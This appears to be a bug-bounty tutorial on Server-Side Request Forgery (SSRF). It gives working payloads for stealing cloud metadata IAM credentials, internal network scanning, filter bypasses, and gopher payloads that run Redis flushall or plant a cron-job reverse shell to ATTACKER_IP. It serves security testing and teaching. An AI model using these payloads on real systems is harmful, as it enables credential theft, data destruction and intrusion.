# SSRF — Server-Side Request Forgery

SSRF is one of those vulnerabilities that looks minor on the surface but can completely destroy a target's infrastructure when chained right. The basic idea is simple — you trick the server into making HTTP requests on your behalf. But where those requests can go is what makes SSRF dangerous: internal services, cloud metadata APIs, localhost admin panels, and in some cases, full internal network access.

Cloud environments (AWS, GCP, Azure) made SSRF a Critical-class bug almost overnight because the metadata endpoint at `169.254.169.254` hands out IAM credentials to whoever asks — and the server will ask if you tell it to.

**CWE:** CWE-918 | **OWASP:** A10:2021 Server-Side Request Forgery  
**Typical Payout:** $500 (blind, no output) to $25,000+ (AWS metadata → IAM key exfiltration)

---

## How It Works

The server has a feature that fetches a URL — a webhook, a preview generator, a PDF renderer, an import function. You control the URL. Instead of pointing it at a legitimate site, you point it at something internal.

```
Normal flow:
User sends → https://api.target.com/fetch?url=https://example.com
Server fetches example.com → returns content to user

SSRF attack:
User sends → https://api.target.com/fetch?url=http://169.254.169.254/latest/meta-data/
Server fetches AWS metadata → IAM credentials returned to attacker
```

The server is making the request from inside the network. Firewalls that block your direct access won't block the server talking to itself.

---

## Step 1 — Find Features That Fetch URLs

Any feature that accepts a URL and fetches it server-side is a potential SSRF vector. Look for:

```
Webhooks              → "send a POST to this URL when X happens"
URL preview / unfurl  → paste a link, app shows a preview
PDF / screenshot gen  → "export this page as PDF" or "take a screenshot of this URL"
Import / fetch        → "import data from URL", "fetch RSS feed"
Image upload by URL   → "enter an image URL" instead of uploading a file
OAuth / SSO callback  → redirect_uri or callback URL
File inclusion        → loading templates or configs from a URL
```

Also check request parameters for anything that looks like it could be a URL:

```bash
waybackurls target.com | grep -iE "url=|link=|src=|source=|dest=|host=|fetch=|load=|path=|uri=|redirect=" | sort -u
```

---

## Step 2 — Basic Detection with an OOB Listener

Before testing internal targets, confirm the server actually fetches the URL. Use an out-of-band listener so you see the request even when the response isn't shown back to you.

Set up a listener on [interactsh](https://app.interactsh.com) or [webhook.site](https://webhook.site), then:

```bash
# Replace with your interactsh/webhook URL
LISTENER="https://YOUR_ID.oast.fun"

curl -s "https://api.target.com/fetch?url=$LISTENER" \
  -H "Cookie: session=YOUR_SESSION"
```

If your listener receives a request — SSRF confirmed. The server fetched your URL. Now push it toward internal targets.

---

## Step 3 — Hit the Cloud Metadata Endpoint

This is the highest-impact target. AWS, GCP, and Azure all expose instance metadata at well-known addresses. If the server is cloud-hosted and SSRF works, always try these.

### AWS

```bash
# Basic metadata
?url=http://169.254.169.254/latest/meta-data/

# IAM role name (tells you what role the server is running as)
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Retrieve actual credentials (replace ROLE_NAME with what you got above)
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

# Returns:
# {
#   "AccessKeyId": "ASIA...",
#   "SecretAccessKey": "...",
#   "Token": "...",
#   "Expiration": "2026-06-29T..."
# }
```

These are live AWS credentials. With them, you can query the AWS API as the server's IAM role — S3 buckets, RDS, Lambda, whatever that role has access to.

### AWS IMDSv2 (newer, requires a token first)

```bash
# Step 1: get a session token
?url=http://169.254.169.254/latest/api/token
# (needs PUT with TTL header — harder to exploit via basic SSRF)

# Many apps still have IMDSv1 enabled — try v1 first
```

### GCP

```bash
?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Header needed: Metadata-Flavor: Google
# If the app passes custom headers through, add that header
```

### Azure

```bash
?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Header needed: Metadata: true

?url=http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```

---

## Step 4 — Internal Network Scanning

If you can't get metadata, use SSRF to probe the internal network. The server's response (or timing) tells you what's running internally.

### Localhost services

```bash
# Common internal services
?url=http://localhost/
?url=http://127.0.0.1/
?url=http://127.0.0.1:8080/
?url=http://127.0.0.1:8443/
?url=http://127.0.0.1:9200/          # Elasticsearch
?url=http://127.0.0.1:6379/          # Redis (raw TCP, may not work via HTTP)
?url=http://127.0.0.1:27017/         # MongoDB
?url=http://127.0.0.1:5432/          # PostgreSQL
?url=http://127.0.0.1:3306/          # MySQL
?url=http://127.0.0.1:9090/          # Prometheus
?url=http://127.0.0.1:4000/          # Various dev servers
```

### Internal IP ranges

```bash
# RFC 1918 private ranges — scan for live hosts
for ip in 10.0.0.{1..20}; do
  response=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://api.target.com/fetch?url=http://$ip/" \
    -H "Cookie: session=YOUR_SESSION")
  echo "$ip → $response"
done

# Also try common internal hostnames
?url=http://internal-api/
?url=http://admin.internal/
?url=http://db.internal/
?url=http://jenkins.internal:8080/
?url=http://grafana.internal:3000/
```

---

## Step 5 — Bypass Filters

Most apps that have SSRF also have some kind of blocklist — they try to block `localhost`, `127.0.0.1`, and `169.254.169.254`. These filters are almost always incomplete.

### Localhost bypasses

```
http://0.0.0.0/
http://0/
http://[::]/                     (IPv6 loopback)
http://[::1]/                    (IPv6 loopback)
http://127.0.0.1:80/
http://127.1/                    (shortened)
http://127.00.00.01/             (octal padding)
http://2130706433/               (decimal IP: 127.0.0.1)
http://0x7f000001/               (hex IP: 127.0.0.1)
http://017700000001/             (octal IP)
```

### Metadata IP bypasses

```
http://169.254.169.254/          (standard)
http://169.254.169.254.nip.io/   (DNS that resolves to the IP)
http://[::ffff:169.254.169.254]/ (IPv6 mapped)
http://0251.0376.0251.0376/      (octal)
http://0xa9fea9fe/               (hex)
http://2852039166/               (decimal)
```

### DNS rebinding

Register a domain that resolves to a public IP on the first DNS lookup (passes the filter) then resolves to `127.0.0.1` on the second lookup (when the server actually connects). Tools like `rbndr.us` can do this for you:

```
http://7f000001.YOUR_PUBLIC_IP.rbndr.us/
```

### Open redirect chaining

If the app blocks internal IPs but follows redirects — use an open redirect on a trusted domain to bounce to the internal target:

```
?url=https://trusted-domain.com/redirect?to=http://169.254.169.254/
```

### URL scheme bypasses

Some apps only block `http://` but not other schemes:

```
file:///etc/passwd
dict://127.0.0.1:6379/info       (Redis via DICT protocol)
gopher://127.0.0.1:6379/_INFO    (Redis via Gopher — can send arbitrary bytes)
```

---

## Step 6 — Blind SSRF

When the app fetches the URL but never shows you the response — you're working blind. You can still prove impact using:

**Out-of-band detection** — your listener logs the request:
```bash
?url=https://YOUR_ID.oast.fun/ssrf-test
```

**Timing oracle** — internal hosts respond faster than external ones. If `http://10.0.0.5/` responds in 2ms but `http://10.0.0.6/` times out after 10s, you know `10.0.0.5` is live.

**DNS lookups only** — even if HTTP is blocked, DNS may not be. Check if the server resolves your hostname via DNS:
```bash
?url=http://ssrf-test.YOUR_DOMAIN.com/
# Check your DNS logs for a query from the target's IP range
```

---

## Step 7 — Protocol Smuggling with Gopher

Gopher protocol lets you send raw bytes to internal services — it's not just HTTP. If `gopher://` is allowed, you can interact with Redis, Memcached, SMTP, and more.

```bash
# Redis — run a command via Gopher
?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A

# More useful — write a cron job for reverse shell (if Redis allows it)
?url=gopher://127.0.0.1:6379/_*3%0D%0A$3%0D%0Aset%0D%0A$1%0D%0A1%0D%0A$57%0D%0A%0A%0A*/1 * * * * bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1%0A%0A%0D%0A
```

---

## Step 8 — SSRF via Less Obvious Inputs

Not every SSRF comes from a `?url=` parameter. These are commonly missed:

**SVG file uploads** — SVG can include external references:
```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<svg>&xxe;</svg>
```

**PDF generators** — if the app generates PDFs from HTML, inject an iframe:
```html
<iframe src="http://169.254.169.254/latest/meta-data/" width=1000 height=1000></iframe>
```

**Webhook URL fields** — test any "notify me at this URL" or "send data to this endpoint" field.

**`X-Forwarded-For` and similar headers** — some apps log and re-fetch URLs from headers.

**OAuth `redirect_uri`** — if the server validates the callback by fetching it first.

**HTML/Markdown import** — importing documents that contain `<img src="...">` or `![](...)`.

---

## Checklist

```
[ ] Find all URL-accepting features: webhooks, previews, imports, image-by-URL
[ ] Set up OOB listener (interactsh or webhook.site) and confirm the server fetches
[ ] Try AWS metadata: http://169.254.169.254/latest/meta-data/
[ ] Try GCP metadata: http://metadata.google.internal/...
[ ] Try Azure metadata: http://169.254.169.254/metadata/instance
[ ] Probe localhost on common ports: 80, 8080, 8443, 9200, 6379
[ ] Scan internal IP range: 10.0.0.x, 172.16.0.x, 192.168.0.x
[ ] If blocked: try IP encoding bypasses (decimal, hex, octal, IPv6)
[ ] Try open redirect chaining to reach internal IPs
[ ] Try file:// and gopher:// schemes
[ ] Test SVG uploads, PDF generators, HTML imports for embedded SSRF
[ ] If blind: use timing differences to detect live internal hosts
```

---

## Severity Guide

| What You Can Access | Severity |
|---------------------|----------|
| AWS/GCP/Azure metadata → IAM credentials | Critical |
| Internal admin panel (Kubernetes, Jenkins, etc.) | Critical |
| Internal database or cache (Redis, MongoDB) | Critical |
| Internal API endpoints with sensitive data | High |
| Port scan of internal network (blind, no data) | Medium |
| Blind SSRF, OOB only, no internal access | Low–Medium |
| SSRF to external URLs only | Info |

---

## Report Template

```
Title: SSRF on /api/fetch?url= — AWS IAM credentials exposed via metadata endpoint

Severity: Critical

Steps to Reproduce:
1. Log in to the app
2. Send the following request:
   GET /api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
   Cookie: session=YOUR_SESSION

3. Response includes the IAM role name, e.g. "ec2-production-role"

4. Retrieve credentials:
   GET /api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-production-role

5. Response:
   {
     "AccessKeyId": "ASIA...",
     "SecretAccessKey": "...",
     "Token": "...",
     "Expiration": "..."
   }

Impact:
Attacker has live AWS credentials with the permissions of the EC2 instance role.
Depending on the role, this may allow access to S3 buckets, RDS databases,
Lambda functions, and other AWS services in the production account.

Evidence:
[curl command + redacted response showing AccessKeyId prefix]
```
